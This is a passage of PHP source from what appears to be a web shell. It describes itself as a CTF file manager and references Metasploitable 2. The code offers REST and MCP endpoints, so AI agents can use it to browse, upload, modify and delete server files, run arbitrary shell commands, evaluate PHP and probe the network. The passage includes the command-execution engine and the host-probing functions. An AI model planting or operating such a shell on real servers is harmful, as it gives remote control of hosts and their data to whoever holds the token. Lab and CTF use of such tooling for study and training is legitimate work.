    return array('/v1/system'=>array('GET'=>'system_info'),'/v1/files'=>array('GET'=>'list_directory','POST'=>'create_file','PUT'=>'write_file','DELETE'=>'recycle_paths'),'/v1/files/read'=>array('GET'=>'read_file'),'/v1/directories'=>array('POST'=>'create_directory'),'/v1/directories/batch'=>array('POST'=>'create_directories'),'/v1/files/touch'=>array('POST'=>'touch_file'),'/v1/files/copy'=>array('POST'=>'copy_path'),'/v1/files/move'=>array('POST'=>'move_path'),'/v1/files/rename'=>array('POST'=>'rename_path'),'/v1/files/permissions'=>array('PATCH'=>'chmod_path'),'/v1/trash'=>array('GET'=>'list_trash','DELETE'=>'purge_trash'),'/v1/trash/restore'=>array('POST'=>'restore_trash'),'/v1/search/names'=>array('GET'=>'search_names'),'/v1/search/contents'=>array('GET'=>'search_contents'),'/v1/archives'=>array('POST'=>'create_zip'),'/v1/archives/extract'=>array('POST'=>'extract_zip'),'/v1/files/upload'=>array('POST'=>'upload_files'),'/v1/files/download'=>array('GET'=>'download_file'),'/v1/files/preview'=>array('GET'=>'preview_file'),'/v1/files/download-zip'=>array('POST'=>'download_selected'),'/v1/terminal'=>array('POST'=>'execute_command'),'/v1/evaluate'=>array('POST'=>'evaluate_php'),'/v1/network/http'=>array('POST'=>'http_request'),'/v1/network/dns'=>array('POST'=>'dns_lookup'),'/v1/network/ports'=>array('POST'=>'port_check'),'/v1/network/whois'=>array('POST'=>'whois_lookup'),'/v1/utils/hash'=>array('POST'=>'hash_data'),'/v1/utils/transform'=>array('POST'=>'transform_text'));
}

function api_base_path() {
    $path = (string)parse_url($_SERVER['REQUEST_URI'] ?? '', PHP_URL_PATH);
    $routePath = api_route_path();
    if ($routePath !== '' && substr($path, -strlen($routePath)) === $routePath) { $path = substr($path, 0, -strlen($routePath)); }
    return rtrim($path, '/') . '/v1';
}

function api_openapi() {
    global $TITLE,$VERSION;
    $paths=array(); $catalog=api_catalog();
    $routes=api_routes(); foreach ($catalog as $name=>$tool) $routes['/v1/tools/' . $name]=array('POST'=>$name);
    foreach ($routes as $route=>$methods) foreach ($methods as $method=>$name) {
        $tool=$catalog[$name]; $operation=array('operationId'=>strtolower($method) . '_' . trim(preg_replace('/[^A-Za-z0-9]+/','_',$route),'_'),'summary'=>$tool['description'],'responses'=>array('200'=>array('description'=>'Successful result'),'400'=>array('description'=>'Invalid arguments'),'401'=>array('description'=>'Bearer token required'),'409'=>array('description'=>'Conflict or existing destination'),'429'=>array('description'=>'Rate limited')));
        if ($method==='GET') {
            $parameters=array(); foreach ((array)$tool['inputSchema']['properties'] as $key=>$schema) $parameters[]=array('in'=>'query','name'=>$key,'required'=>in_array($key,$tool['inputSchema']['required'],true),'schema'=>$schema);
            $operation['parameters']=$parameters;
        } else $operation['requestBody']=array('required'=>true,'content'=>array('application/json'=>array('schema'=>$tool['inputSchema'])));
        if ($route==='/v1/files/upload') $operation['requestBody']['content']['multipart/form-data']=array('schema'=>array('type'=>'object','properties'=>array('path'=>array('type'=>'string'),'upload[]'=>array('type'=>'array','items'=>array('type'=>'string','format'=>'binary'))),'required'=>array('upload[]')));
        if (in_array($route,array('/v1/files/download','/v1/files/preview','/v1/files/download-zip'),true)) $operation['responses']['200']['content']=array('application/octet-stream'=>array('schema'=>array('type'=>'string','format'=>'binary')));
        $paths[substr($route,3)][strtolower($method)]=$operation;
    }
    return array('openapi'=>'3.1.0','info'=>array('title'=>$TITLE . ' API','version'=>$VERSION),'servers'=>array(array('url'=>api_base_path())),'security'=>array(array('bearerAuth'=>array())),'components'=>array('securitySchemes'=>array('bearerAuth'=>array('type'=>'http','scheme'=>'bearer'))),'paths'=>$paths);
}

function serve_mcp() {
    $method=$_SERVER['REQUEST_METHOD'];
    if ($method!=='POST') { header('Allow: POST'); api_fail(405,'method_not_allowed','Method not allowed.'); }
    $accept=array();
    foreach (explode(',',$_SERVER['HTTP_ACCEPT']??'') as $entry) {
        $parts=array_map('trim',explode(';',$entry)); $mime=strtolower(array_shift($parts)); $quality=1.0;
        foreach ($parts as $parameter) if (preg_match('/^q=([0-9.]+)$/i',$parameter,$match)) $quality=(float)$match[1];
        if ($quality>0) $accept[]=$mime;
    }
    if (!in_array('application/json',$accept,true) || !in_array('text/event-stream',$accept,true)) api_fail(406,'not_acceptable','Not acceptable.');
    $versions=array('2025-11-25','2025-06-18','2025-03-26');
    if (isset($_SERVER['HTTP_MCP_PROTOCOL_VERSION']) && !in_array($_SERVER['HTTP_MCP_PROTOCOL_VERSION'],$versions,true)) api_fail(400,'unsupported_protocol','Unsupported MCP-Protocol-Version header.');
    try { $request=api_input(); } catch (ShellApiError $error) { if ($error->errorName==='invalid_json') api_send(array('jsonrpc'=>'2.0','id'=>null,'error'=>array('code'=>-32700,'message'=>'Parse error')),400); throw $error; }
    if (is_object($request) && ($request->jsonrpc??null)==='2.0' && !property_exists($request,'method') && (is_string($request->id??null) || is_int($request->id??null) || is_float($request->id??null)) && (property_exists($request,'result') xor property_exists($request,'error')) && (!property_exists($request,'error') || (is_object($request->error) && is_int($request->error->code??null) && is_string($request->error->message??null)))) { http_response_code(202); exit; }
    if (!is_object($request) || ($request->jsonrpc??null)!=='2.0' || !is_string($request->method??null) || $request->method==='' || (property_exists($request,'params') && !is_object($request->params))) api_send(array('jsonrpc'=>'2.0','id'=>null,'error'=>array('code'=>-32600,'message'=>'Invalid Request')),400);
    if (!property_exists($request,'id')) { http_response_code(202); exit; }
    $id=$request->id;
    if (!is_string($id) && !is_int($id) && !is_float($id)) api_send(array('jsonrpc'=>'2.0','id'=>null,'error'=>array('code'=>-32600,'message'=>'Invalid request ID')),400);
    $params=$request->params??(object)array();
    if (!is_object($params)) api_send(array('jsonrpc'=>'2.0','id'=>$id,'error'=>array('code'=>-32602,'message'=>'params must be an object.')));
    switch ($request->method) {
        case 'initialize':
            if (!is_string($params->protocolVersion??null) || !is_object($params->capabilities??null) || !is_object($params->clientInfo??null) || !is_string($params->clientInfo->name??null) || !is_string($params->clientInfo->version??null)) api_send(array('jsonrpc'=>'2.0','id'=>$id,'error'=>array('code'=>-32602,'message'=>'protocolVersion, capabilities and clientInfo are required.')));
            $version=in_array($params->protocolVersion,$versions,true) ? $params->protocolVersion : $versions[0];
            api_send(array('jsonrpc'=>'2.0','id'=>$id,'result'=>array('protocolVersion'=>$version,'capabilities'=>array('tools'=>array('listChanged'=>false)),'serverInfo'=>array('name'=>'locust','version'=>'1.0.0'),'instructions'=>'Authorized CTF file manager. Review sensitive tools before calling. Explicit confirmation is required for command execution, PHP evaluation and permanent deletion. Bearer authentication is required on every request. This is a stateless JSON-response Streamable HTTP endpoint.')));
        case 'ping': api_send(array('jsonrpc'=>'2.0','id'=>$id,'result'=>(object)array()));
        case 'tools/list':
            if (isset($params->cursor)) api_send(array('jsonrpc'=>'2.0','id'=>$id,'error'=>array('code'=>-32602,'message'=>'All tools are returned in one page; omit cursor.')));
            api_send(array('jsonrpc'=>'2.0','id'=>$id,'result'=>array('tools'=>array_values(api_catalog()))));
        case 'tools/call':
            if (!is_string($params->name??null) || !isset(api_catalog()[$params->name]) || (property_exists($params,'arguments') && !is_object($params->arguments))) api_send(array('jsonrpc'=>'2.0','id'=>$id,'error'=>array('code'=>-32602,'message'=>'Unknown tool or malformed tool call.')));
            try { $result=api_execute($params->name,$params->arguments??(object)array()); $failed=isset($result['ok']) && !$result['ok']; }
            catch (ShellApiError $error) { $result=array('ok'=>false,'error'=>api_error($error)); $failed=true; }
            catch (Throwable $error) { api_send(array('jsonrpc'=>'2.0','id'=>$id,'error'=>array('code'=>-32603,'message'=>'Internal tool error.'))); }
            $content=array(array('type'=>'text','text'=>json_encode($result,JSON_INVALID_UTF8_SUBSTITUTE|JSON_UNESCAPED_SLASHES)));
            if ($params->name==='preview_file' && !$failed && $result['preview_type']==='image') $content[]=array('type'=>'image','data'=>$result['content'],'mimeType'=>$result['mime_type']);
            api_send(array('jsonrpc'=>'2.0','id'=>$id,'result'=>array('content'=>$content,'structuredContent'=>$result,'isError'=>$failed)));
        default: api_send(array('jsonrpc'=>'2.0','id'=>$id,'error'=>array('code'=>-32601,'message'=>'Method not found.')));
    }
}

function serve_api($route) {
    global $API_RATE_LIMIT;
    try {
        api_authenticate();
        if ($route==='/v1/mcp') serve_mcp();
        $method=$_SERVER['REQUEST_METHOD'];
        if ($method==='GET' && $route==='/v1') {
            $discovery=array('api_version'=>'v1','mcp_endpoint'=>api_base_path() . '/mcp','openapi'=>api_base_path() . '/openapi.json','authentication'=>'Bearer token','rate_limit_per_minute'=>$API_RATE_LIMIT,'routes'=>api_routes(),'tools'=>array_values(api_catalog()),'client_only'=>array('Terminal window controls, clipboard, clear and keyboard history','Editor highlighting and Ctrl+S','Drag/drop selection and upload progress'),'tool_call'=>array('method'=>'POST','path'=>api_base_path(),'body'=>array('tool'=>'list_directory','arguments'=>(object)array())));
            if (panel_state_degraded()) { $discovery['warnings']=array('Lockout and rate-limit protection is inactive: panel state storage is unavailable on this host.'); }
            api_send(array('ok'=>true,'data'=>$discovery));
        }
        if ($method==='GET' && $route==='/v1/openapi.json') api_send(api_openapi());
        if ($method==='GET' && $route==='/v1/tools') api_send(array('ok'=>true,'data'=>array('tools'=>array_values(api_catalog()))));
        $routes=api_routes();
        if ($route==='/v1') {
            if ($method!=='POST') { header('Allow: GET, POST'); api_fail(405,'method_not_allowed','Method not allowed.'); }
            $body=api_input();
            if (!is_object($body) || !is_string($body->tool??null) || !is_object($body->arguments??null) || array_diff(array_keys(get_object_vars($body)),array('tool','arguments'))) api_fail(400,'invalid_request','Invalid request.');
            $data=api_execute($body->tool,$body->arguments);
            api_send(array('ok'=>$data['ok']??true,'data'=>$data));
        }
        if (preg_match('~^/v1/tools/([A-Za-z0-9_]+)$~',$route,$match)) $routes[$route]=array('POST'=>$match[1]);
        if (!isset($routes[$route])) { if (in_array($route,array('/v1/tools','/v1/openapi.json'),true)) { header('Allow: GET'); api_fail(405,'method_not_allowed','Use GET.'); } api_fail(404,'not_found','Unknown API route.'); }
        if (!isset($routes[$route][$method])) { header('Allow: ' . implode(', ',array_keys($routes[$route]))); api_fail(405,'method_not_allowed','HTTP method not allowed for this route.'); }
        $name=$routes[$route][$method]; $catalog=api_catalog();
        if (!isset($catalog[$name])) api_fail(404,'unknown_tool','Unknown tool.');
        if ($route==='/v1/files/upload' && strpos(strtolower($_SERVER['CONTENT_TYPE']??''),'multipart/form-data')===0) {
            $fields=$_POST;
            $expected=$fields['upload_count']??null; unset($fields['upload_count']);
            $args=api_validate((object)$fields,array('type'=>'object','properties'=>array('path'=>$catalog[$name]['inputSchema']['properties']->path),'required'=>array(),'additionalProperties'=>false));
            $directory=api_directory($args['path']??null);
            $files=$_FILES['upload']??null;
            if (!is_array($files) || !is_array($files['name']??null) || !is_array($files['tmp_name']??null) || !is_array($files['error']??null) || !$files['name']) api_fail(400,'invalid_upload','Invalid upload.');
            if ($expected!==null && (!is_string($expected) || !ctype_digit($expected) || (int)$expected!==count($files['name']))) api_fail(400,'upload_count_mismatch','Upload count mismatch.');
            $results=array();
            foreach ($files['name'] as $index=>$filename) {
                if (!is_string($filename) || $filename==='' || strpos($filename,"\0")!==false || !is_string($files['tmp_name'][$index]??null) || !is_int($files['error'][$index]??null)) api_fail(400,'invalid_upload','Malformed upload.');
                $destination=$directory . '/' . $filename;
                $validName=$filename!=='.' && $filename!=='..' && strpbrk($filename,'\\/:')===false;
                $ok=$validName && $files['error'][$index]===UPLOAD_ERR_OK && available_path($destination) && @move_uploaded_file($files['tmp_name'][$index],$destination);
                $results[]=array('name'=>$filename,'path'=>$destination,'ok'=>$ok,'upload_error_code'=>$files['error'][$index],'error'=>$ok ? null : 'Upload failed.');
            }
            $ok=!in_array(false,array_column($results,'ok'),true);
            api_send(array('ok'=>$ok,'data'=>array('ok'=>$ok,'results'=>$results)));
        }
        if ($method==='GET') {
            $properties=(array)$catalog[$name]['inputSchema']['properties']; $fields=$_GET;
            foreach ($fields as $key=>$value) if (($properties[$key]['type']??null)==='integer' && is_string($value) && preg_match('/^[0-9]+$/D',$value)) $fields[$key]=(int)$value;
            $arguments=(object)$fields;
        } else $arguments=api_input();
        if (in_array($route,array('/v1/files/download','/v1/files/preview','/v1/files/download-zip'),true)) {
            $args=api_validate($arguments,$catalog[$name]['inputSchema']);
            if ($name==='download_selected') stream_file(selected_archive(api_directory($args['path']??null),array_map('api_path',$args['paths'])),'application/zip',false,'selected-files.zip');
            $path=api_path($args['path']);
            if (!is_file($path) || !is_readable($path)) api_fail(404,'file_unavailable','File not found or unreadable.');
            if ($name==='preview_file') { $preview=preview_info($path); if (!$preview) api_fail(415,'preview_unavailable','Preview unavailable.'); header("Content-Security-Policy: sandbox; default-src 'none'; frame-ancestors 'none'"); stream_file($path,$preview['mime'],true); }
            stream_file($path,'application/octet-stream');
        }
        $data=api_execute($name,$arguments);
        api_send(array('ok'=>$data['ok']??true,'data'=>$data));
    } catch (ShellApiError $error) { api_send(array('ok'=>false,'error'=>api_error($error)),$error->getCode()); }
    catch (Throwable $error) { api_send(array('ok'=>false,'error'=>array('code'=>'internal_error','message'=>'Internal API error.')),500); }
}

// -------- HELPERS --------
function hh($s) {
    if (!isset($s)) { return ''; }
    return htmlspecialchars($s, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8');
}

function get_val($arr, $key, $def) {
    if (isset($arr[$key])) { return $arr[$key]; }
    return $def;
}

function ini_bytes($value) {
    $units = array('K' => 1024, 'M' => 1048576, 'G' => 1073741824);
    $value = trim($value);
    return (int)((float)$value * get_val($units, strtoupper(substr($value, -1)), 1));
}

function format_size($bytes) {
    if ($bytes < 1024) { return $bytes . ' B'; }
    if ($bytes < 1048576) { return round($bytes / 1024, 2) . ' KB'; }
    if ($bytes < 1073741824) { return round($bytes / 1048576, 2) . ' MB'; }
    return round($bytes / 1073741824, 2) . ' GB';
}

function set_message($ok, $success, $failure) {
    global $msg, $msgIsError;
    $msg = $ok ? $success : $failure;
    $msgIsError = !$ok;
}

function csrf_field() {
    return '<input type="hidden" name="csrf" value="' . hh($_SESSION['csrf']) . '">';
}

function page_url($changes = array()) {
    global $cwd;
    $params = array_merge(array('d' => $cwd), $_GET, $changes);
    unset($params['del'], $params['logout']);
    return '?' . hh(http_build_query($params, '', '&', PHP_QUERY_RFC3986));
}

function available_path($path) {
    return !file_exists($path) && !is_link($path);
}

function can_delete_path($path) {
    if (is_link($path)) { return true; }
    $real = realpath($path);
    if ($real === false || dirname($real) === $real) { return false; }
    $real = str_replace('\\', '/', $real);
    $self = str_replace('\\', '/', realpath(__FILE__));
    if (DIRECTORY_SEPARATOR === '\\') { $real = strtolower($real); $self = strtolower($self); }
    $trash = str_replace('\\', '/', trash_root());
    if (DIRECTORY_SEPARATOR === '\\') { $trash = strtolower($trash); }
    return $real !== $self && !(is_dir($path) && strpos($self, rtrim($real, '/') . '/') === 0)
        && $real !== $trash && strpos($real, $trash . '/') !== 0 && strpos($trash, rtrim($real, '/') . '/') !== 0;
}

function copy_destination_valid($source, $destination) {
    $source = realpath($source);
    $parent = realpath(dirname($destination));
    if ($source === false || $parent === false || !available_path($destination)) { return false; }
    $source = str_replace('\\', '/', $source);
    $destination = str_replace('\\', '/', $parent . '/' . basename($destination));
    if (DIRECTORY_SEPARATOR === '\\') { $source = strtolower($source); $destination = strtolower($destination); }
    return $destination !== $source && strpos($destination, rtrim($source, '/') . '/') !== 0;
}

function search_name_matches($name, $pattern) {
    if (strpbrk($pattern, '*?') === false) { return stripos($name, $pattern) !== false; }
    $expression = str_replace(array('\\*', '\\?'), array('.*', '.'), preg_quote($pattern, '/'));
    return preg_match('/^' . $expression . '$/i', $name) === 1;
}

function search_files($directory, $query, $contentSearch, &$results) {
    $limit = $contentSearch ? 100 : 200;
    if (count($results) >= $limit) { return; }
    $handle = @opendir($directory);
    if (!$handle) { return; }
    while (($name = readdir($handle)) !== false && count($results) < $limit) {
        if ($name === '.' || $name === '..') { continue; }
        $path = $directory . '/' . $name;
        if (is_link($path)) { continue; }
        if (!$contentSearch && search_name_matches($name, $query)) { $results[] = $path; }
        if ($contentSearch && is_file($path) && filesize($path) < 1048576) {
            $content = @file_get_contents($path);
            if ($content !== false && stripos($content, $query) !== false) { $results[] = $path; }
        }
        if (is_dir($path)) { search_files($path, $query, $contentSearch, $results); }
    }
    closedir($handle);
}

function zip_directory($zip, $directory, $prefix) {
    $handle = @opendir($directory);
    if (!$handle) { return false; }
    $ok = true;
    while (($name = readdir($handle)) !== false) {
        if ($name === '.' || $name === '..') { continue; }
        $path = $directory . '/' . $name;
        $entry = $prefix . '/' . $name;
        if (is_link($path)) { $ok = false; break; }
        if (is_dir($path)) {
            if (!$zip->addEmptyDir($entry) || !zip_directory($zip, $path, $entry)) { $ok = false; break; }
        } elseif (!$zip->addFile($path, $entry)) { $ok = false; break; }
    }
    closedir($handle);
    return $ok;
}

function compare_entries($left, $right) {
    global $cwd, $sort, $order;
    if ($sort === 'size') { $comparison = (int)@filesize($cwd . '/' . $left) <=> (int)@filesize($cwd . '/' . $right); }
    elseif ($sort === 'mtime') { $comparison = (int)@filemtime($cwd . '/' . $left) <=> (int)@filemtime($cwd . '/' . $right); }
    elseif ($sort === 'perm') { $comparison = ((int)@fileperms($cwd . '/' . $left) & 0777) <=> ((int)@fileperms($cwd . '/' . $right) & 0777); }
    else { $comparison = strnatcasecmp($left, $right); }
    if ($comparison === 0) { $comparison = strcmp($left, $right); }
    return $order === 'desc' ? -$comparison : $comparison;
}

function table_heading($label, $key) {
    global $sort, $order;
    $next = $sort === $key && $order === 'asc' ? 'desc' : 'asc';
    $icon = $sort === $key ? ($order === 'asc' ? 'arrow-up' : 'arrow-down') : 'arrow-up-down';
    return '<a href="' . page_url(array('sort' => $key, 'order' => $next, 'page' => 1)) . '" style="color:inherit; text-shadow:none;">' . hh($label) . ' <i data-lucide="' . $icon . '" class="icon" style="width:11px;height:11px;"></i></a>';
}

// -------- CWD CALCULATION --------
$cwd = get_val($_GET, 'd', '');
$invalidCwd = $cwd !== '' && !@is_dir($cwd);
if ($cwd === '' || $invalidCwd) { $cwd = @getcwd(); }
@chdir($cwd);
$cwd = @getcwd();
if (!$cwd) { $cwd = dirname(__FILE__); }

// -------- ADVANCED SYSTEM INFO PROBING (PHP 5.2+ COMPATIBLE) --------
function probe_server_ip() {
    if (isset($_SERVER['SERVER_ADDR']) && $_SERVER['SERVER_ADDR'] !== '' && $_SERVER['SERVER_ADDR'] !== '::1') {
        return $_SERVER['SERVER_ADDR'];
    }
    if (isset($_SERVER['LOCAL_ADDR']) && $_SERVER['LOCAL_ADDR'] !== '' && $_SERVER['LOCAL_ADDR'] !== '::1') {
        return $_SERVER['LOCAL_ADDR'];
    }
    $h = function_exists('php_uname') ? @php_uname('n') : (function_exists('gethostname') ? @gethostname() : '');
    if ($h !== '' && function_exists('gethostbyname')) {
        $ip = @gethostbyname($h);
        if ($ip !== '' && $ip !== $h && $ip !== '127.0.0.1') { return $ip; }
    }
    if (isset($_SERVER['HTTP_HOST'])) {
        $parts = explode(':', $_SERVER['HTTP_HOST']);
        $ip = function_exists('gethostbyname') ? @gethostbyname($parts[0]) : '';
        if ($ip !== '' && $ip !== $parts[0]) { return $ip; }
        return $parts[0];
    }
    $localIp = function_exists('gethostbyname') ? @gethostbyname('localhost') : '';
    if ($localIp !== 'localhost' && $localIp !== '') {
        return $localIp;
    }
    return '127.0.0.1';
}

function probe_client_ip() {
    if (isset($_SERVER['HTTP_CLIENT_IP']) && $_SERVER['HTTP_CLIENT_IP'] !== '') {
        return $_SERVER['HTTP_CLIENT_IP'];
    }
    if (isset($_SERVER['HTTP_X_FORWARDED_FOR']) && $_SERVER['HTTP_X_FORWARDED_FOR'] !== '') {
        $ips = explode(',', $_SERVER['HTTP_X_FORWARDED_FOR']);
        return trim($ips[0]);
    }
    if (isset($_SERVER['REMOTE_ADDR']) && $_SERVER['REMOTE_ADDR'] !== '') {
        return $_SERVER['REMOTE_ADDR'];
    }
    return '127.0.0.1';
}

function probe_ram_info() {
    // Linux /proc/meminfo (Metasploitable 2 / Ubuntu / Debian / CentOS / RHEL)
    if (@is_readable('/proc/meminfo')) {
        $data = @file_get_contents('/proc/meminfo');
        if ($data) {
            $total = 0; $free = 0; $avail = 0; $buffers = 0; $cached = 0;
            if (preg_match('/MemTotal:\s+(\d+)\s+kB/i', $data, $m)) { $total = (int)$m[1] * 1024; }
            if (preg_match('/MemFree:\s+(\d+)\s+kB/i', $data, $m)) { $free = (int)$m[1] * 1024; }
            if (preg_match('/MemAvailable:\s+(\d+)\s+kB/i', $data, $m)) { $avail = (int)$m[1] * 1024; }
            if (preg_match('/Buffers:\s+(\d+)\s+kB/i', $data, $m)) { $buffers = (int)$m[1] * 1024; }
            if (preg_match('/Cached:\s+(\d+)\s+kB/i', $data, $m)) { $cached = (int)$m[1] * 1024; }
            
            $realFree = $avail > 0 ? $avail : ($free + $buffers + $cached);
            if ($total > 0) {
                $used = $total - $realFree;
                $pct = round(($used / $total) * 100, 1);
                return format_size($used) . ' / ' . format_size($total) . ' (' . $pct . '%)';
            }
        }
    }
    
    // macOS sysctl + vm_stat
    if (strtoupper(substr(PHP_OS, 0, 6)) === 'DARWIN' && function_exists('shell_exec')) {
        $total = (int)trim((string)@shell_exec('sysctl -n hw.memsize 2>/dev/null'));
        $vmstat = (string)@shell_exec('vm_stat 2>/dev/null');
        if ($total > 0 && $vmstat !== '') {
            $pageSize = 4096;
            if (preg_match('/page size of (\d+) bytes/i', $vmstat, $m)) { $pageSize = (int)$m[1]; }
            $freePages = 0;
            foreach (array('Pages free', 'Pages inactive', 'Pages speculative', 'Pages purgeable') as $pageKey) {
                if (preg_match('/' . preg_quote($pageKey, '/') . ':\s+(\d+)/i', $vmstat, $m)) { $freePages += (int)$m[1]; }
            }
            $used = max(0, $total - ($freePages * $pageSize));
            $pct = round(($used / $total) * 100, 1);
            return format_size($used) . ' / ' . format_size($total) . ' (' . $pct . '%)';
        }
    }

    // Windows PowerShell / WMIC
    $isWin = (strtoupper(substr(PHP_OS, 0, 3)) === 'WIN' || DIRECTORY_SEPARATOR === '\\');
    if ($isWin && function_exists('shell_exec')) {
        $ps = @shell_exec('powershell -NoProfile -Command "$o=Get-CimInstance Win32_OperatingSystem; Write-Output ($o.TotalVisibleMemorySize.ToString()+\':\'+$o.FreePhysicalMemory.ToString())" 2>&1');
        if ($ps && strpos($ps, ':') !== false) {
            $parts = explode(':', trim($ps));
            $total = (int)trim($parts[0]) * 1024;
            $free = (int)trim($parts[1]) * 1024;
            if ($total > 0) {
                $used = $total - $free;
                $pct = round(($used / $total) * 100, 1);
                return format_size($used) . ' / ' . format_size($total) . ' (' . $pct . '%)';
            }
        }
    }
    
    // Fallback: PHP memory allocation
    $phpMem = function_exists('memory_get_usage') ? memory_get_usage(true) : 0;
    $phpLimit = @ini_get('memory_limit');
    if (!$phpLimit) { $phpLimit = 'N/A'; }
    return 'PHP: ' . format_size($phpMem) . ' (limit: ' . $phpLimit . ')';
}

function probe_disk_info($dir) {
    $total = @disk_total_space($dir);
    $free = @disk_free_space($dir);
    if ($total !== false && $total > 0 && $free !== false) {
        $used = $total - $free;
        $pct = round(($used / $total) * 100, 1);
        return format_size($free) . ' free / ' . format_size($total) . ' (' . $pct . '% used)';
    }
    return 'N/A';
}

// -------- POSIX PROCESS TREE TERMINATION --------
function posix_process_children() {
    if (!function_exists('proc_open') || !function_exists('proc_close')) { return array(); }
    $descriptors = array(0 => array('file', '/dev/null', 'r'), 1 => array('pipe', 'w'), 2 => array('file', '/dev/null', 'w'));
    $pipes = array();
    $process = @proc_open('ps -A -o pid=,ppid=', $descriptors, $pipes);
    if (!is_resource($process)) { return array(); }
    $output = (string)stream_get_contents($pipes[1]);
    fclose($pipes[1]);
    proc_close($process);
    $children = array();
    foreach (preg_split('/\r\n|\n/', $output) as $line) {
        if (preg_match('/^\s*(\d+)\s+(\d+)\s*$/', $line, $match)) { $children[(int)$match[2]][] = (int)$match[1]; }
    }
    return $children;
}

function posix_process_tree($pid) {
    $children = posix_process_children();
    $tree = array();
    $seen = array((int)$pid => true);
    $queue = array((int)$pid);
    while ($queue) {
        $current = array_shift($queue);
        $direct = isset($children[$current]) ? $children[$current] : array();
        foreach ($direct as $child) {
            if (!isset($seen[$child])) { $seen[$child] = true; $tree[] = $child; $queue[] = $child; }
        }
    }
    return $tree;
}

function posix_kill_tree($pid, $killGroup = false) {
    $pid = (int)$pid;
    // "kill 0" would signal the caller's own process group.
    if ($pid <= 0) { return; }
    if (!function_exists('proc_open') || !function_exists('proc_close')) { return; }
    $targets = posix_process_tree($pid);
    $targets[] = $pid;
    $signal = function ($name) use (&$targets, $pid, $killGroup) {
        $commands = array();
        // dash rejects "kill -TERM -- -pgid", so signal the group with pkill instead.
        if ($killGroup) { $commands[] = 'pkill -' . $name . ' -g ' . $pid . ' 2>/dev/null'; }
        foreach ($targets as $target) { $commands[] = 'kill -' . $name . ' ' . $target . ' 2>/dev/null'; }
        $descriptors = array(0 => array('file', '/dev/null', 'r'), 1 => array('file', '/dev/null', 'w'), 2 => array('file', '/dev/null', 'w'));
        $pipes = array();
        $process = @proc_open(implode('; ', $commands), $descriptors, $pipes);
        if (is_resource($process)) { proc_close($process); }
    };
    $signal('TERM');
    sleep(1);
    foreach (posix_process_tree($pid) as $late) { if (!in_array($late, $targets, true)) { $targets[] = $late; } }
    $signal('KILL');
}

// -------- ROBUST EXECUTION ENGINE (UBUNTU 8.04 / METASPLOITABLE 2 / WIN SUPPORT) --------
function run_raw_cmd($cmd, $workingDir) {
    $result = array('output' => '', 'exit_code' => null, 'timed_out' => false);
    foreach (array('proc_open', 'proc_get_status', 'proc_close') as $required) {
        if (function_exists($required)) { continue; }
        $result['output'] = '[Command execution unavailable: ' . $required . ' is disabled.]';
        return $result;
    }
    $tempDirectory = panel_temp_dir();
    $outputPath = @tempnam($tempDirectory, 'ctf-output-');
    $errorPath = @tempnam($tempDirectory, 'ctf-error-');
    if (!$outputPath || !$errorPath) {
        if ($outputPath) { @unlink($outputPath); }
        if ($errorPath) { @unlink($errorPath); }
        $result['output'] = '[Cannot create command output files.]';
        return $result;
    }
    $isWin = DIRECTORY_SEPARATOR === '\\';
    $nullDevice = $isWin ? 'NUL' : '/dev/null';
    $descriptors = array(0 => array('file', $nullDevice, 'r'), 1 => array('file', $outputPath, 'w'), 2 => array('file', $errorPath, 'w'));
    $environment = getenv();
    foreach (array('SHELL_API_TOKEN', 'SHELL_UI_PASSWORD', 'SHELL_MASTER_PASSWORD') as $secret) {
        foreach ($environment as $name => $value) { if (strcasecmp($name, $secret) === 0) { unset($environment[$name]); } }
    }
    $systemRoot = $isWin ? (getenv('SystemRoot') ?: 'C:\\Windows') : '';
    $environment['PATH'] = dirname(PHP_BINARY) . PATH_SEPARATOR . ($isWin ? $systemRoot . '\\System32' . PATH_SEPARATOR : '') . (string)getenv('PATH');
    $command = $isWin ? $cmd . ' 2>&1' : 'export PATH=$PATH:/bin:/sbin:/usr/bin:/usr/sbin; (' . $cmd . ') 2>&1';
    $pipes = array();
    $process = @proc_open($command, $descriptors, $pipes, $workingDir, $environment);
    if (!is_resource($process)) {
        @unlink($outputPath); @unlink($errorPath);
        $result['output'] = '[Cannot start command.]';
        return $result;
    }
    ignore_user_abort(true);
    $started = microtime(true);
    $limited = false;
    while (true) {
        $status = proc_get_status($process);
        clearstatcache(true, $outputPath); clearstatcache(true, $errorPath);
        $limited = filesize($outputPath) + filesize($errorPath) > 1048576;
        if (!$status['running']) {
            if ($status['exitcode'] >= 0) { $result['exit_code'] = $status['exitcode']; }
            break;
        }
        $result['timed_out'] = microtime(true) - $started >= 30;
        if ($limited || $result['timed_out']) {
            $childPid = (int)$status['pid'];
            if ($isWin) {
                $killDescriptors = array(0 => array('file', $nullDevice, 'r'), 1 => array('file', $nullDevice, 'w'), 2 => array('file', $nullDevice, 'w'));
                $killPipes = array();
                $killer = @proc_open('taskkill /PID ' . $childPid . ' /T /F', $killDescriptors, $killPipes);
                if (is_resource($killer)) { proc_close($killer); }
            } else {
                posix_kill_tree($childPid);
            }
            if (function_exists('proc_terminate')) { @proc_terminate($process); }
            break;
        }
        usleep(100000);
    }
    $closedCode = proc_close($process);
    if ($result['exit_code'] === null && $closedCode >= 0) { $result['exit_code'] = $closedCode; }
    $result['output'] = (string)@file_get_contents($outputPath, false, null, 0, 1048576);
    $remaining = 1048576 - strlen($result['output']);
    if ($remaining > 0) { $result['output'] .= (string)@file_get_contents($errorPath, false, null, 0, $remaining); }
    @unlink($outputPath); @unlink($errorPath);
    if ($limited) { $result['output'] .= "\n[Stopped: output exceeded 1 MB.]"; }
    if ($result['timed_out']) { $result['output'] .= "\n[Stopped: command exceeded 30 seconds.]"; }
    if ($result['output'] === '') {
        $result['output'] = $result['exit_code'] === null ? '[Process ended; exit status unavailable.]' : '[Process exited with code ' . $result['exit_code'] . ' (no output).]';
    }
    return $result;
}

function try_exec($cmd, $workingDir) {
    $cmd = trim($cmd);
    if (DIRECTORY_SEPARATOR === '\\') {
        $parts = preg_split('/\s+/', $cmd, 2);
        $base = strtolower($parts[0]);
        $args = isset($parts[1]) ? $parts[1] : '';
        $aliases = array('ls' => 'dir', 'll' => 'dir', 'la' => 'dir', 'pwd' => 'cd', 'cat' => 'type', 'which' => 'where', 'id' => 'whoami', 'ifconfig' => 'ipconfig', 'uname' => 'ver', 'ps' => 'tasklist', 'grep' => 'findstr');
        if (isset($aliases[$base])) {
            if (($base === 'ls' || $base === 'll' || $base === 'la') && substr($args, 0, 1) === '-') { $args = ''; }
            $cmd = $aliases[$base] . ($args === '' ? '' : ' ' . $args);
        }
    }
